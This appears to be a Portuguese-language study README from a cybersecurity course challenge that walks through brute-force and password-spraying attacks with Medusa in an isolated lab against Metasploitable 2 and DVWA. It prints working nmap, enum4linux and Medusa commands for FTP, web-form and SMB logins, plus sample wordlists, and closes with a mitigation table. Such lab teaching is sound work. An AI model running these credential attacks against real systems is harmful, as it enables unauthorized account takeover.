🛡️ Estudo Técnico: Ataques de Força Bruta com Kali Linux e Medusa

Nota sobre este repositório: Este projeto consiste em uma documentação técnica e guia prático de referência desenvolvido como parte do desafio de Cibersegurança da DIO, explorando a teoria, sintaxe e contramedidas de ataques de força bruta em ambientes controlados.

📋 Visão Geral

O objetivo deste estudo é documentar o funcionamento de ferramentas automatizadas de auditoria de credenciais — especificamente o Medusa no Kali Linux — aplicadas a serviços comumente expostos em ambientes de teste (como Metasploitable 2 e DVWA), além de consolidar as estratégias de defesa para mitigar essas vulnerabilidades.

🎯 Conceitos Abordados

• Arquitetura de isolamento de rede para laboratórios de segurança (Host-Only).
• Diferença prática entre Brute Force tradicional e Password Spraying.
• Sintaxe e módulos do Medusa para os protocolos FTP, HTTP e SMB.
• Medidas de hardening e prevenção contra ataques automatizados.

🏗️ Arquitetura de Referência do Laboratório

Para testes de intrusão seguros, utiliza-se uma topologia isolada em hipervisor (como o Oracle VirtualBox) configurada em modo Host-Only, impedindo que o tráfego de ataque alcance redes externas.
Mostrar código
Baixar SVG do diagrama

📂 Estrutura do Repositório

Mostrar código
Baixar SVG do diagrama

🛠️ Reconhecimento e Preparação


1. Mapeamento de Serviços (Nmap)

O primeiro passo em qualquer auditoria é identificar portas abertas e versões dos serviços em execução no alvo:
bash
nmap -sV -p 21,80,139,445 192.168.56.102
Use o código com cuidado.

2. Estruturação de Wordlists

Em cenários de teste controlado, utilizam-se dicionários enxutos para validar o comportamento dos serviços sem gerar sobrecarga:
wordlists/users.txt
text
admin
user
msfadmin
service
guest
Use o código com cuidado.
wordlists/passwords.txt
text
123456
password
admin
msfadmin
toor
Use o código com cuidado.

⚔️ Cenários de Ataque e Sintaxe (Medusa)


1. Força Bruta em FTP (Porta 21)

O protocolo FTP não criptografa o tráfego e carece de mecanismos nativos de bloqueio por tentativas falhas.
• Comando:bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
Use o código com cuidado.
• Análise dos parâmetros:
	• -h: Endereço IP do servidor alvo.
	• -U / -P: Arquivos contendo a lista de usuários e senhas.
	• -M ftp: Define o módulo do protocolo FTP.
	• -t 4: Executa 4 conexões paralelas (threads).

2. Automação em Formulário Web (DVWA)

Em aplicações web, o ataque direciona-se à rota de autenticação, analisando a resposta HTTP para distinguir falhas de sucesso.
• Comando (DVWA nível Low):bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M http -m DIR:/dvwa/vulnerabilities/brute/ -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m DENY-SIGNAL:"Username and/or password incorrect."
Use o código com cuidado.
• Análise dos parâmetros:
	• -m DIR: Caminho relativo da página de login.
	• -m FORM: Estrutura dos parâmetros enviados na requisição, onde ^USER^ e ^PASS^ são substituídos dinamicamente pelo Medusa.
	• -m DENY-SIGNAL: String retornada pela página que indica falha na autenticação.

3. Enumeração e Password Spraying em SMB (Portas 139/445)

Enquanto a força bruta testa várias senhas em um único usuário (gerando bloqueio de conta), o Password Spraying testa uma única senha comum em diversos usuários.
• Etapa 1 — Enumeração de usuários válidos:bash
enum4linux -U 192.168.56.102
Use o código com cuidado.
• Etapa 2 — Execução do Spraying:bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt -t 2
Use o código com cuidado.
(O parâmetro -p em minúsculo define uma senha única fixa para ser testada contra toda a lista -U).

🛡️ Medidas de Mitigação e Defesa

Para proteger infraestruturas contra as técnicas documentadas acima, aplicam-se as seguintes camadas de controle:

Vetor de Ataque	Medida de Mitigação Recomendada
Credenciais Fracas
	Política rigorosa de senhas (mínimo de 12+ caracteres, complexidade e bloqueio de senhas vazadas).
Tentativas Ilimitadas
	Configuração de Account Lockout (bloqueio temporário após falhas) e uso de Fail2Ban para bloqueio de IP.
Roubo de Credenciais
	Implementação obrigatória de Autenticação Multifator (MFA) em serviços críticos.
Protocolos Legados
	Desativação do FTP tradicional em favor de SFTP (via SSH) ou FTPS.
Formulários Web
	Uso de CAPTCHA, Rate Limiting na camada de aplicação e regras de WAF (Web Application Firewall).
Serviço SMB
	Bloqueio de sessões nulas (Null Sessions), desativação do SMBv1 e exigência de assinatura digital (SMBv3).

🛡️ Medidas de Mitigação e DefesaExportar para as Planilhas

📚 Referências Técnicas

• Medusa Parallel Network Login Auditor — Documentação Oficial
• Kali Linux Tools — Medusa
• OWASP Foundation — Brute Force Attack
